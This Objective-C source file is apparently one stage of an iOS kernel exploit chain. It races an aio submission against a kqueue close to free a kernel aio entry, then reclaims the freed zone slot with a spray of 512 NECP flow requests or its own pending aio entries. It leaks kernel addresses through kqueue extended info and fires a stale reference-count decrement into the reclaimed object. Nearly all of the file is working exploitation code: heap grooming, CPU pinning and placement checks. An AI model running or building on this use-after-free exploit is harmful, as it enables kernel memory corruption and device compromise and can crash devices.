//
//  KRWChainT8Controller.m — KERNEL T8: the aio->NECP reclaim composite
//  (the 192-class convergence lane). krw8.
//
//  The chain (every claim VA+insn cited in
//  ios-xnu-hunt/findings/2026-11-21_necp_client_flow_reclaim_path.md):
//    STEP 1 anchor  — the 84530 oracle E1 (the zone-neighborhood anchor).
//    STEP 2 stage   — necp_open + 8 clients + 512 pre-built ADD_FLOW
//                    requests (the reclaim vehicle; no entitlement on the
//                    flow path). The shape matrix finds the working flags.
//    STEP 3 arm     — Documents/t8_race_arm.txt gates the RACE stage.
//                    Unarmed = the DRY LANE (the battery without the race,
//                    PANIC-FREE — the lane proof).
//    STEP 4 race    — ONE per fresh boot: occupant -> kq -> dup(keep) ->
//                    closer-armed -> racer (SIGEV_KEVENT). EAGAIN = the
//                    window. The closer thread ITSELF fires the battery
//                    right after close() returns — the SAME CPU as the
//                    free (the v5 flaw fixed: the AVE2/apfs churn ran on
//                    the main thread's affinity tag and could not see the
//                    freeing CPU's zone magazine LIFO; findings §7).
//    STEP 5 witness — E2 + the verdict (the 17:33 budget law: E2=none =
//                    the AIO budget consumed = the success signal; the
//                    panic's rc names the claimant slot).
//    STEP 6 teardown— close(keep) = the second put (PANIC-POSSIBLE), then
//                    close(nfd) = the flow cleanup (the corrupted-flow
//                    receipt channel — a flow hit at +0x2c by the stale
//                    put shows there).
//
//  hasKread UNTOUCHED. T8 is a receipt collector — no kread claims, no
//  slide, no magic. The panic rc math (E1 + k*0xc0, the 17:33 law) is the
//  placement proof. PANIC-POSSIBLE (the armed race stage only).
//  ONE TAP. Fresh boot law.
//

#import "KRWChainT8Controller.h"
#import "P179NecpFlowSpray.h"
#import "P063AioKqueueLeak.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <mach/vm_map.h>
#import <pthread.h>
#import <fcntl.h>
#import <unistd.h>
#import <string.h>
#import <stdlib.h>
#import <stdio.h>
#import <errno.h>
#import <aio.h>
#import <sys/syscall.h>
#import <sys/errno.h>
#import <sys/event.h>
#import <sys/socket.h>
#import <stdatomic.h>
#import <mach/mach_time.h>

/* v3 (2026-12-13): the address map BEFORE the second put, the SELF reclaim
   mode, and the honest flow verdict. */
#define T8_BUILD @"t8-necp-reclaim-v6-stagingcanary"   /* v4: the witness map (the
   receipt: the armed race HIT + 512/512 flows + SURVIVED — but the
   silent-corruption receipt was discarded with the fd close). */

#ifndef SIGEV_KEVENT
#define SIGEV_KEVENT 4   /* the AVEOpenSmoke Darwin law (tap line 11258) */
#endif

/* ---- the logging (the P177 self-contained pattern — both trees) --------- */

static int t8_logfd = -1;
static void t8_log(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof buf, fmt, ap);
    va_end(ap);
    fprintf(stderr, "%s\n", buf);
    fflush(stderr);
    if (t8_logfd >= 0) {
        write(t8_logfd, buf, strlen(buf));
        write(t8_logfd, "\n", 1);
        fcntl(t8_logfd, F_FULLFSYNC);
    }
}

/* ---- the aio race core (the v5 mechanics, ONE iteration — the v6 law) --- */

static volatile int t8_stop = 0;
static volatile int t8_lookup = -1;
static volatile int t8_do_close = 0;
static int t8_file = -1;
static uint8_t t8_buf[64];

static void t8_pin(int tag) {
    thread_t t = mach_thread_self();
    thread_affinity_policy_data_t p = { .affinity_tag = tag };
    thread_policy_set(t, THREAD_AFFINITY_POLICY, (thread_policy_t)&p,
                      THREAD_AFFINITY_POLICY_COUNT);
    mach_port_deallocate(mach_task_self(), t);
}

static void t8_fill_none(struct aiocb *cb) {
    memset(cb, 0, sizeof *cb);
    cb->aio_fildes = t8_file;
    cb->aio_buf = t8_buf;
    cb->aio_nbytes = 1;
    cb->aio_sigevent.sigev_notify = SIGEV_NONE;
}

static void t8_fill_kevent(struct aiocb *cb, int kq) {
    memset(cb, 0, sizeof *cb);
    cb->aio_fildes = t8_file;
    cb->aio_buf = t8_buf;
    cb->aio_nbytes = 1;
    cb->aio_sigevent.sigev_notify = SIGEV_KEVENT;
    cb->aio_sigevent.sigev_signo = kq;
}

static int t8_aio_read(struct aiocb *cb) {
    int rc = aio_read(cb);
    if (rc != 0 && errno == EINVAL)
        rc = (int)syscall(SYS_aio_read, cb);
    return rc;
}

static void t8_reap(struct aiocb *cb) {
    aio_cancel(cb->aio_fildes, cb);
    for (int i = 0; i < 100000; i++) {
        int e = aio_error(cb);
        if (e != EINPROGRESS) break;
    }
    aio_return(cb);
}

/* ---- v3: the kqueue address map (the 84530 channel, READ-ONLY) ------------
   Every SIGEV_KEVENT aio entry appears on its kqueue as an EVFILT_AIO knote
   whose kqext_sdata is the entry's kernel address (P063's channel). That
   turns "what sits at victim + k*0xc0?" into a read instead of a panic. */
#ifndef PROC_PIDFDKQUEUE_EXTINFO
#define PROC_PIDFDKQUEUE_EXTINFO 9
#endif
extern int proc_pidfdinfo(int, int, int, void *, int);

struct t8_kev {
    uint64_t ident; int16_t filter; uint16_t flags; int32_t qos;
    uint64_t udata; uint32_t fflags; uint32_t xflags; int64_t data;
    uint64_t ext[4];
};
struct t8_kqext {
    struct t8_kev kev; uint64_t sdata; int status; int sfflags;
    uint64_t reserved[2];
};

/* The kernel addresses of up to `max` SIGEV_KEVENT aio entries attached to
   kqueue `kq` (0 when the channel is closed or none is attached). */
static int t8_kq_entries(int kq, uint64_t *out, int max) {
    struct t8_kqext infos[64];
    memset(infos, 0, sizeof infos);
    int ret = proc_pidfdinfo(getpid(), kq, PROC_PIDFDKQUEUE_EXTINFO,
                             infos, (int)sizeof infos);
    if (ret <= 0) return 0;
    int n = 0, count = ret > 64 ? 64 : ret;
    for (int i = 0; i < count && n < max; i++)
        if (infos[i].kev.filter == -3 && infos[i].sdata >= 0xffff000000000000ULL)
            out[n++] = infos[i].sdata;
    return n;
}

/* ---- v3 SELF reclaim mode (opt-in: Documents/t8_mode_self.txt) -------------
   Reclaim with OUR OWN pending aio entries. Same type = same memory pool on
   every boot (the notes' "self-churn is the only deterministic lane"), and
   each entry's address is readable through its kqueue, so the claimant is
   NAMED before the stale put fires.
   PANIC-AT-EXIT: if the stale put lands on one of these live entries its
   reference count goes 1 -> 0 while the entry stays queued; the entry then
   underflow-panics when it completes, is cancelled, or when the process
   exits. Leave the app in the foreground and REBOOT after reading the log. */
#define T8_SELF_N 12   /* v5: Darwin per-process aio in-flight limit is ~16; 48 could never stage */
static struct aiocb t8_self_cb[T8_SELF_N];
static int t8_self_kq = -1, t8_self_prfd = -1, t8_self_pwfd = -1;
static int t8_self_n = 0;
static int t8_self_errno = 0;   /* v5: why staging stopped (0 = never attempted/ok) */
static int t8_self_rc = 0;      /* v6: the raw aio_read return (errno=0 with rc!=0
                                  falsified the budget theory — log both) */
static int t8_canary_n = -1;    /* v6: PRE-RACE staging canary (1 entry, STEP3):
                                  canary ok + post-close fail = the close/race
                                  context kills staging, not the aio budget */
static volatile int t8_self_mode = 0;

static void t8_fire_self(void) {
    int p[2] = { -1, -1 };
    t8_self_kq = kqueue();
    if (t8_self_kq < 0 || pipe(p) != 0) {
        if (t8_self_kq >= 0) { close(t8_self_kq); t8_self_kq = -1; }
        return;
    }
    t8_self_prfd = p[0]; t8_self_pwfd = p[1];   /* never written: reads stay pending */
    for (int i = 0; i < T8_SELF_N; i++) {
        struct aiocb *cb = &t8_self_cb[i];
        memset(cb, 0, sizeof *cb);
        cb->aio_fildes = t8_self_prfd;
        cb->aio_buf = t8_buf;
        cb->aio_nbytes = 1;
        cb->aio_sigevent.sigev_notify = SIGEV_KEVENT;
        cb->aio_sigevent.sigev_signo = t8_self_kq;
        cb->aio_sigevent.sigev_value.sival_ptr = cb;
        int arc = t8_aio_read(cb);
        if (arc != 0) { t8_self_errno = errno; t8_self_rc = arc; break; }
        t8_self_n++;
    }
}

/* ---- the battery (pre-staged in STEP 2, fired on the closer's CPU) ------ */

#define T8_CLIENTS 8
#define T8_FLOWS_PER 64
#define T8_BATTERY_N (T8_CLIENTS * T8_FLOWS_PER)

struct t8_req {
    uint8_t cid[16];
    uint8_t req[NECP179_FLOW_REQ_SIZE];
    /* v2 readback: the kernel copyout writes the flow's state back INTO req
       (the result/uuid area +0x00..0x0f and the stats RMW +0x24..0x3c) —
       snapshot both after every call. The discarded receipt channel. */
    uint8_t snap_res[0x10];
    uint8_t snap_st[0x18];
};
static struct t8_req t8_reqs[T8_BATTERY_N];
static int t8_req_n = 0;
static int t8_nfd = -1;
static int t8_flows_ok = 0;
static uint64_t t8_spray_us = 0;

static volatile int t8_closed = 0;   /* v2: the closer's done flag — the main
   thread gives the closer a 200 ms window (the 02:25 receipt: the closer
   missed the kq and the fallback fired 3 s late, squandering the magazine
   LIFO). After the window, main does the close+battery itself. */
static volatile int t8_spray_go = 0;   /* plain volatile — the memory-ordering
   law is the P177 sprayGo pattern: the closer only reads it after its own
   close() returns, and the battery is idempotent (spray_go cleared before
   firing). The done flag IS atomic (the main thread's bounded wait). */
static atomic_int t8_spray_done = 0;

static void t8_fire_battery(void) {
    static mach_timebase_info_data_t tb;
    if (!tb.denom) mach_timebase_info(&tb);
    uint64_t t0 = mach_absolute_time();
    int ok = 0;
    for (int i = 0; i < t8_req_n; i++) {
        int rc = necp179_add_flow_req(t8_nfd, t8_reqs[i].cid,
                                      t8_reqs[i].req, NECP179_FLOW_REQ_SIZE);
        if (rc == 0) {
            ok++;
            /* v2: the copyout landed the flow state in req — keep it */
            memcpy(t8_reqs[i].snap_res, t8_reqs[i].req, 0x10);
            memcpy(t8_reqs[i].snap_st, t8_reqs[i].req + 0x24, 0x18);
        }
    }
    uint64_t t1 = mach_absolute_time();
    t8_spray_us = (t1 - t0) * tb.numer / tb.denom / 1000;
    t8_flows_ok = ok;
    atomic_store(&t8_spray_done, 1);
}

/* The closer thread: pin(3) — the SAME affinity tag the v5 closer used, so
   the free (the first put, inside close()) lands on the CPU whose zone
   magazine the battery then allocates from (the LIFO top — the structural
   fix for the v5 verdict "external churn loses to self-recycle"). */
static void *t8_closer(void *arg) {
    (void)arg;
    t8_pin(3);
    while (!t8_stop) {
        if (t8_do_close) {
            int fd = t8_lookup;
            if (fd >= 0) {
                t8_lookup = -1;
                close(fd);              /* the FIRST put — the free, THIS cpu */
                if (t8_self_mode) t8_fire_self();   /* v3: same-cpu, same-type reclaim */
                if (t8_spray_go) {
                    t8_spray_go = 0;
                    t8_fire_battery();  /* same-CPU magazine LIFO — the claim */
                }
                t8_closed = 1;          /* v2: the window flag */
            }
        }
    }
    return NULL;
}

/* ---- the sequencer ------------------------------------------------------- */

@implementation KRWChainT8Controller

+ (NSString *)tap {
    NSMutableString *out = [NSMutableString string];
    NSString *docs = [NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject] ?: @"";
    /* ARC's jump law: the STEP-2 HOLD gotos jump forward to the tail label,
       so every ObjC pointer must be declared HERE with a constant (nil)
       initializer — a non-constant strong init in the jumped-over span is
       "cannot jump from this goto statement to its label" (the CI receipt). */
    NSFileManager *fm = nil;
    NSString *bp = nil;
    t8_logfd = open([docs stringByAppendingPathComponent:
                     @"t8_necp_reclaim_log.txt"].fileSystemRepresentation,
                    O_CREAT | O_WRONLY | O_TRUNC, 0644);

    t8_log("=== t8 session %s BUILD %s ===",
           [LabLocalMilitaryNow() UTF8String] ?: "?", T8_BUILD.UTF8String);
    t8_log("%s", [LabDeviceProfile identBlock].UTF8String ?: "");
    t8_log("KERNEL T8 — the aio->NECP reclaim composite (the 192-class lane).");
    t8_log("hasKread untouched. Receipt collector only. ONE TAP. Fresh boot law.");
    t8_log("");

    /* STEP 1 — the anchor (the 84530 oracle) */
    uint64_t e1 = [P063AioKqueueLeak witnessEntryKptr];
    t8_log("STEP1 anchor E1=0x%llx (the 84530 oracle — the zone neighborhood)",
           (unsigned long long)e1);
    /* v4 WITNESS MAP — the P063 v5 law read four deep: SAME value across
       observations = deterministic self-recycle; MOVED = the neighborhood
       went to churn. Logged pre-race so the post-race re-run (STEP5c) has
       the reference. */
    /* v5: ONE map call, not three — every oracle call spends per-process aio
       budget, and the 12/17 v4 run showed 0/0/0 right after a good E1 (the
       witness channel needs its requests reaped before it works again). */
    {
        uint64_t w0 = [P063AioKqueueLeak witnessEntryKptr];
        t8_log("STEP1 witness[0] entry=0x%llx %s", (unsigned long long)w0,
               w0 == 0 ? "(zero — witness channel unavailable, aio budget)" :
               w0 == e1 ? "(= E1 — the slot self-recycles)" :
               "(moved — the zone is churning)");
    }

    /* STEP 2 — the NECP stage */
    t8_nfd = necp179_open_fd();
    if (t8_nfd < 0) {
        t8_log("STEP2 necp_open FAIL errno=%d — HOLD (the NECP lane decode-owed)", errno);
        goto hold;
    }
    uint8_t cids[T8_CLIENTS][16];
    int clients_ok = 0;
    for (int i = 0; i < T8_CLIENTS && clients_ok < T8_CLIENTS; i++) {
        uint8_t cid[16];
        if (necp179_add_client(t8_nfd, cid) == 0)
            memcpy(cids[clients_ok++], cid, 16);   /* compact — no holes */
    }
    t8_log("STEP2 necp fd=%d clients %d/%d", t8_nfd, clients_ok, T8_CLIENTS);
    if (clients_ok == 0) {
        t8_log("STEP2 ADD fails on this build — the params blob shape decode-owed. HOLD.");
        goto hold;
    }

    /* the shape matrix (the recipe decode: 0x0000 = the guaranteed
       persistent-flow path — the unconditional kalloc at 0xfffffff00a0b6394;
       the window [0x23,0xf0] — 0x24 = the exact fixed header) */
    static const uint16_t fl_cand[3] = {0x00, 0x04, 0x40};
    int best = -1;
    for (int k = 0; k < 3; k++) {
        uint8_t sa[16];
        necp179_sa_fill(sa, 10, 188, 0, (uint8_t)(1 + k), (uint16_t)(6666 + k));
        int rc = necp179_add_flow(t8_nfd, cids[0], sa, fl_cand[k]);
        t8_log("STEP2 matrix flags=0x%02x rc=%d errno=%d", fl_cand[k], rc, errno);
        if (rc == 0 && best < 0) best = fl_cand[k];
    }
    if (best < 0) {
        t8_log("STEP2 no working ADD_FLOW shape — decode-owed. HOLD (nothing raced).");
        goto hold;
    }
    t8_log("STEP2 working shape flags=0x%02x %s", best,
           best == 0x00 ? "(the GUARANTEED persistent path)" : "(check the recipe file)");

    /* pre-stage the battery */
    t8_req_n = 0;
    for (int c = 0; c < clients_ok && t8_req_n < T8_BATTERY_N; c++) {
        for (int f = 0; f < T8_FLOWS_PER && t8_req_n < T8_BATTERY_N; f++) {
            struct t8_req *r = &t8_reqs[t8_req_n++];
            memcpy(r->cid, cids[c], 16);
            uint8_t sa[16];
            necp179_sa_fill(sa, 10, (uint8_t)(99 + c), (uint8_t)(f >> 8),
                            (uint8_t)(f & 0xff), (uint16_t)(0x5000 + f));
            necp179_req_fill(r->req, sa, (uint16_t)best);
        }
    }
    t8_log("STEP2 battery staged: %d requests (8 clients x 64, unique sockaddrs)",
           t8_req_n);

    /* STEP 3 — the arm gate */
    fm = [NSFileManager defaultManager];
    t8_self_mode = [fm fileExistsAtPath:
                    [docs stringByAppendingPathComponent:@"t8_mode_self.txt"]];
    BOOL armed = [fm fileExistsAtPath:
                  [docs stringByAppendingPathComponent:@"t8_race_arm.txt"]];
    if (!armed) {
        t8_log("STEP3 t8_race_arm.txt ABSENT — the DRY LANE (PANIC-FREE):");
        t8_log("      the battery fires WITHOUT the race — the lane proof.");
        t8_fire_battery();
        t8_log("STEP3 DRY flows_ok=%d/%d in %llu us",
               t8_flows_ok, t8_req_n, (unsigned long long)t8_spray_us);
        close(t8_nfd); t8_nfd = -1;
        t8_log("STEP3 DRY teardown done (the flow cleanup ran).");
        t8_log("STEP3 raise t8_race_arm.txt (ARMORY) + a FRESH BOOT to run the race.");
        t8_log("=== T8 DRY-LANE COMPLETE flows=%d/%d — ARM to race ===",
               t8_flows_ok, t8_req_n);
        [out appendFormat:
         @"T8 DRY-LANE flows=%d/%d (%llu us) clients=%d shape=0x%02x — ARM to race",
         t8_flows_ok, t8_req_n, (unsigned long long)t8_spray_us,
         clients_ok, best];
        if (t8_logfd >= 0) close(t8_logfd);
        t8_logfd = -1;
        return out;
    }
    t8_log("STEP3 t8_race_arm.txt PRESENT — the armed race. PANIC-POSSIBLE.");
    if (t8_self_mode) {
        /* v6 canary: ONE self-shaped entry staged and reaped BEFORE the race.
           If this works, the aio channel is healthy and any post-close
           staging failure is the close/race context, not budget. */
        int p[2] = { -1, -1 };
        int ckq = kqueue();
        if (ckq >= 0 && pipe(p) == 0) {
            struct aiocb ccb;
            memset(&ccb, 0, sizeof ccb);
            ccb.aio_fildes = p[0];
            ccb.aio_buf = t8_buf;
            ccb.aio_nbytes = 1;
            ccb.aio_sigevent.sigev_notify = SIGEV_KEVENT;
            ccb.aio_sigevent.sigev_signo = ckq;
            int crc = t8_aio_read(&ccb);
            int cerrno = errno;
            t8_canary_n = (crc == 0) ? 1 : 0;
            if (crc == 0) {
                char one[1] = { 'Z' };
                (void)write(p[1], one, 1);
                for (int i = 0; i < 100000; i++) {
                    if (aio_error(&ccb) != EINPROGRESS) break;
                    usleep(10);
                }
                (void)aio_cancel(p[0], &ccb);
                if (aio_error(&ccb) != EINPROGRESS) (void)aio_return(&ccb);
            }
            close(ckq); close(p[0]); close(p[1]);
            t8_log("STEP3 canary: pre-race staging %s (rc=%d errno=%d)",
                   t8_canary_n == 1 ? "OK — the aio channel is healthy" : "FAILED",
                   crc, cerrno);
        } else {
            if (ckq >= 0) close(ckq);
            t8_canary_n = 0;
            t8_log("STEP3 canary: kqueue/pipe setup failed");
        }
    }
    t8_log("      ONE TAP PER FRESH BOOT. The second put fires at the teardown.");
    /* v2.1 the TRAIN gate: the aio close-race mechanics + the NECP ABI were
       decoded on the xnu-12377 family (23F77 / 23H30). The 21.x trains (12
       mini 21D50, A13 22G100) and the 13432 train (the 17) have NOT been
       decoded for this lane — the armed race HOLDs there (the race body's
       aio_workq_entry layout +0x2c and the NECP action numbering are
       train-specific). The dry lane (PANIC-FREE) still runs anywhere. */
    {
        LabSku sk = [LabDeviceProfile sku];
        if (!(sk == LabSkuA14_23F77 || LabSkuIsA12X(sk))) {
            t8_log("STEP3 TRAIN GATE: this SKU is not a decoded 12377-family "
                   "lane — the armed race HOLDs (the dry lane receipts above "
                   "still stand; decode the train first).");
            close(t8_nfd); t8_nfd = -1;
            t8_log("=== T8 HOLD (train gate) — the dry lane is the receipt ===");
            [out appendString:@"T8 HOLD (train gate — undecoded train)"];
            if (t8_logfd >= 0) close(t8_logfd);
            t8_logfd = -1;
            return out;
        }
    }

    /* STEP 4 — the race */
    bp = [docs stringByAppendingPathComponent:@"t8_aio_backing.bin"];
    t8_file = open(bp.fileSystemRepresentation, O_CREAT | O_RDWR | O_TRUNC, 0644);
    if (t8_file < 0) {
        t8_log("STEP4 backing open FAIL errno=%d — HOLD", errno);
        goto hold;
    }
    uint8_t wbuf[4096];
    memset(wbuf, 0x61, sizeof wbuf);
    if (write(t8_file, wbuf, sizeof wbuf) > 0) fsync(t8_file);  /* the 17:32 law */

    t8_pin(7);   /* the main thread's tag (the v5 law) */
    t8_spray_go = 1;
    atomic_store(&t8_spray_done, 0);
    t8_stop = 0;
    pthread_t closer;
    if (pthread_create(&closer, NULL, t8_closer, NULL) != 0) {
        t8_log("STEP4 pthread_create FAIL — HOLD");
        t8_spray_go = 0;
        goto hold;
    }

    struct aiocb occ;
    t8_fill_none(&occ);
    if (t8_aio_read(&occ) != 0) {
        t8_reap(&occ);
        t8_log("STEP4 occupant submit FAIL — HOLD");
        t8_stop = 1; pthread_join(closer, NULL);
        goto hold;
    }

    int kq = kqueue();
    int keep = -1;
    if (kq < 0 || (keep = dup(kq)) < 0) {
        t8_log("STEP4 kq/dup FAIL errno=%d — HOLD", errno);
        if (kq >= 0) close(kq);
        t8_reap(&occ);
        t8_stop = 1; pthread_join(closer, NULL);
        goto hold;
    }

    t8_lookup = kq;
    t8_closed = 0;
    t8_do_close = 1;                     /* arm the closer (spray_go held) */
    t8_fill_kevent(&occ, kq);
    int rc = t8_aio_read(&occ);          /* the racer — races the close */
    int saved = errno;
    t8_do_close = 0;
    /* v2: give the closer a 200 ms window to take the kq itself (the free +
       the battery on ITS cpu = the magazine-LIFO design). Only if it truly
       missed does main close — and then the battery fires IMMEDIATELY (the
       3 s wait is gone). */
    for (int i = 0; i < 200 && !t8_closed; i++) usleep(1000);
    if (t8_lookup == kq) { t8_lookup = -1; close(kq); }

    int window = (rc != 0 && saved == EAGAIN);
    t8_log("STEP4 racer rc=%d errno=%d window=%s",
           rc, saved, window ? "HIT (EAGAIN — the entry freed)" : "miss");
    t8_reap(&occ);

    /* v2: the fallback fires IMMEDIATELY (50 ms max wait — the 02:25 receipt
       squandered the LIFO window with a 3 s wait). The main-thread close (if
       the closer missed) put the free on MAIN's cpu — so the main-thread
       battery is same-cpu CORRECT in that path. */
    for (int i = 0; i < 50 && !atomic_load(&t8_spray_done); i++) usleep(1000);
    int fallback = 0;
    if (!atomic_load(&t8_spray_done) && t8_spray_go) {
        t8_spray_go = 0;
        fallback = 1;
        t8_fire_battery();               /* same-cpu (main closed the kq) */
        t8_log("STEP4 battery on MAIN (the closer missed — main closed, same-cpu OK)");
    }
    if (atomic_load(&t8_spray_done))
        t8_log("STEP4 battery fired: flows_ok=%d/%d in %llu us (%s-cpu)%s",
               t8_flows_ok, t8_req_n, (unsigned long long)t8_spray_us,
               fallback ? "main" : "closer",
               window ? "" : " — window missed, the flows allocate fresh");

    /* STEP 5 — the witness + the verdict (the 17:33 budget law). v2.1 the
       dead-witness guard: the 84530 leak is FIXED on the 26.7+/27 trains
       (p84530 header law) — on 23H30 the witness returns 0 because the
       CHANNEL is dead, not because the budget held. Do not misclassify. */
    uint64_t e2 = [P063AioKqueueLeak witnessEntryKptr];
    const char *verdict;
    if (e1 == 0 && e2 == 0) {
        verdict = "WITNESS DEAD on this SKU (the 84530 fix train) — the panic "
                  "rc math is the ONLY placement proof here";
    } else if (e2 == 0) {
        verdict = "none — AIO budget consumed (the 17:33 law: the leak HELD = the success signal; the panic's rc names the claimant slot)";
    } else if (e2 == e1) {
        verdict = "SAME-SLOT — an aio entry self-recycled (the v5 result; the battery lost the LIFO)";
    } else {
        verdict = "MOVED — a non-aio object claimed the neighborhood (the battery candidate)";
    }
    t8_log("STEP5 E2=0x%llx verdict: %s", (unsigned long long)e2, verdict);
    t8_log("STEP5 flows_ok=%d — if >0 and the budget held, a necp_client_flow (0xb0)");
    t8_log("      is the leading claimant of the freed 0xc0 slot.");

    /* v3 STEP 5b — THE ADDRESS MAP, read BEFORE the second put. The racer's
       knote lives on this kqueue while `keep` holds it, and its kqext_sdata is
       the racer entry's kernel address = the freed slot (the victim). Every
       SIGEV_KEVENT entry visible here is listed with its distance from E1 in
       0xc0 units, so the placement is known without waiting for a panic. */
    uint64_t vent[8];
    int nv = t8_kq_entries(keep, vent, 8);
    uint64_t victim = 0;
    for (int i = 0; i < nv; i++) {
        uint64_t d = vent[i] - e1;
        t8_log("STEP5b racer knote[%d] entry=0x%llx  - E1 = 0x%llx (%s %llu x 0xc0)",
               i, (unsigned long long)vent[i], (unsigned long long)d,
               (d % 0xc0) == 0 ? "=" : "!=", (unsigned long long)(d / 0xc0));
        if (victim == 0) victim = vent[i];
    }
    if (nv == 0)
        t8_log("STEP5b no SIGEV_KEVENT knote visible on this kqueue (nv=0): the "
               "victim address is unknown this run");
    t8_log("STEP5b self mode=%s self entries pending=%d",
           t8_self_mode ? "ON" : "off", t8_self_n);
    if (t8_self_mode && t8_self_n == 0)
        t8_log("STEP5b self staging FAILED at entry 0: aio_read rc=%d errno=%d "
               "(v6: errno=0 with a failure is NOT the aio budget — with the "
               "pre-race canary=%s this splits budget-vs-close/race-context)",
               t8_self_rc, t8_self_errno,
               t8_canary_n == 1 ? "OK so the close/race context kills staging" :
               t8_canary_n == 0 ? "ALSO FAILED pre-race — the aio channel itself" :
               "not run");
    /* v4: when the racer's knote is invisible (nv=0) the deltas still mean
       something against the SAME-BOOT anchor E1. */
    uint64_t anchor5b = victim ? victim : e1;
    int self_at_victim = -1, self_candidates = 0;
    if (t8_self_mode && t8_self_kq >= 0) {
        uint64_t se[T8_SELF_N];
        int ns = t8_kq_entries(t8_self_kq, se, T8_SELF_N);
        for (int i = 0; i < ns; i++) {
            uint64_t delta = se[i] - anchor5b;
            if (victim && se[i] == victim) { self_at_victim = i; self_candidates++; }
            else if (victim && se[i] > victim && delta % 0xc0 == 0 && delta / 0xc0 <= 64)
                self_candidates++;
            t8_log("STEP5b self[%d] entry=0x%llx  delta from %s=0x%llx", i,
                   (unsigned long long)se[i], victim ? "victim" : "E1",
                   (unsigned long long)delta);
        }
        t8_log("STEP5b self map: %d of %d pending entries visible, %d in the "
               "%s 0xc0 ladder, at the freed slot itself: %s",
               ns, t8_self_n, self_candidates, victim ? "victim's" : "E1's",
               self_at_victim >= 0 ? "YES" : "no");
    }
    /* v4 STEP5c — the post-race witness re-run. The P063 v5 law decides the
       reclaim question WITHOUT the panic: SAME as pre-race = the slot
       self-recycled into our own aio family (the second put then hits our
       own object — the panic-at-exit path); MOVED = a foreign claimant took
       the neighborhood (the battery's necp_client_flow 0xb0 class). */
    uint64_t wpost1 = [P063AioKqueueLeak witnessEntryKptr];
    uint64_t wpost2 = [P063AioKqueueLeak witnessEntryKptr];
    {
        const char *wverdict =
            (wpost1 == 0 || wpost2 == 0) ? "WITNESS UNAVAILABLE post-race (aio budget — NOT evidence of dead)" :
            (wpost1 == wpost2 && wpost1 == e1) ? "SAME — the slot self-recycled into the aio family" :
            (wpost1 == wpost2) ? "MOVED-CONSISTENT — a non-aio claimant holds the old neighborhood" :
            "MOVED-UNSTABLE — the zone churned post-race";
        t8_log("STEP5c post-race witness: 0x%llx / 0x%llx (pre-race E1=0x%llx): %s",
               (unsigned long long)wpost1, (unsigned long long)wpost2,
               (unsigned long long)e1, wverdict);
    }

    /* STEP 6 — the second put (the stale release). What it does is fixed by
       the 26.5 kernel: an atomic decrement of the 32-bit word at slot+0x2c of
       whatever object holds the freed slot. 0 -> underflow panic. 1 -> the aio
       free routine runs on that object. Anything else -> a silent decrement. */
    t8_log("STEP6 close(keep): the second put, into the word at 0x%llx + 0x2c. PANIC-POSSIBLE.",
           (unsigned long long)victim);
    close(keep);
    t8_log("STEP6 close(keep) returned — the put fired into whatever holds the slot.");

    /* v3 STEP 6a — WHAT THE PUT HIT, from the address map (not a guess).
       Read off the 26.5 kernel (2026-12-13, 23F77 cache):
         - necp_client_flow (0xb0, the NECP battery's 192-class object): +0x2c
           is a plain 32-bit interface field set at ADD_FLOW. A stale put there
           is either an underflow panic (field 0) or a harmless decrement. It
           can never become a kernel write. The NECP battery is therefore not
           a route to kernel read/write on 26.5; it stays only as the dry
           lane's filler.
         - aio_workq_entry (0xb8, our own pending entries): +0x2c IS the
           reference count. A stale put on a live entry takes it 1 -> 0; the
           aio free routine then refuses (the entry is still queued) and the
           entry stays alive with no reference. That is the object worth
           studying, and the reclaim is deterministic because the type is ours.
       The v2 "re-issue scan" and "client-result diff" were removed: neither
       reads the word the put changes. */
    if (self_at_victim >= 0) {
        t8_log("STEP6a A SELF ENTRY OCCUPIES THE FREED SLOT (self index %d). The", self_at_victim);
        t8_log("      stale put decremented a LIVE aio entry's reference count.");
        t8_log("      Keep those reads pending and REBOOT after saving this log.");
    } else if (t8_self_mode && self_candidates > 0) {
        t8_log("STEP6a %d self entries sit in the victim's 0xc0 ladder but none at", self_candidates);
        t8_log("      the slot itself: the put landed on an unknown neighbour.");
    } else if (t8_self_mode) {
        t8_log("STEP6a no self entry reached the freed slot this run: the put was");
        t8_log("      a decrement into free or foreign memory. No kernel r/w claim.");
    } else {
        t8_log("STEP6a NECP mode: the flows cannot turn this put into a kernel");
        t8_log("      write on 26.5 (their +0x2c is a plain integer field). Add");
        t8_log("      Documents/t8_mode_self.txt to run the self-reclaim mode.");
    }
    t8_log("STEP6a hasKread untouched. The address map above is the receipt.");

    t8_log("STEP6 close(nfd) — the flow cleanup (the corrupted-flow receipt channel).");
    close(t8_nfd); t8_nfd = -1;
    t8_log("STEP6 necp fd closed — the flow teardown ran.");
    t8_stop = 1;
    pthread_join(closer, NULL);
    close(t8_file); t8_file = -1;
    t8_log("=== T8 SURVIVED the armed race — the receipts above (+ the panic file, if any) ===");
    t8_log("    window=%s flows_ok=%d/%d E1=0x%llx E2=0x%llx",
           window ? "HIT" : "miss", t8_flows_ok, t8_req_n,
           (unsigned long long)e1, (unsigned long long)e2);
    t8_log("    hasKread untouched — the panic rc math is the placement proof.");

    [out appendFormat:
     @"T8 ARMED window=%@ flows=%d/%d E1=0x%llx E2=0x%llx SURVIVED — receipt log t8_necp_reclaim_log.txt",
     window ? @"HIT" : @"miss", t8_flows_ok, t8_req_n,
     (unsigned long long)e1, (unsigned long long)e2];
    if (t8_logfd >= 0) close(t8_logfd);
    t8_logfd = -1;
    return out;

hold:
    if (t8_nfd >= 0) { close(t8_nfd); t8_nfd = -1; }
    if (t8_file >= 0) { close(t8_file); t8_file = -1; }
    t8_log("=== T8 HOLD — the receipts above name the blocked stage ===");
    [out appendString:@"T8 HOLD — see t8_necp_reclaim_log.txt"];
    if (t8_logfd >= 0) close(t8_logfd);
    t8_logfd = -1;
    return out;
}

@end
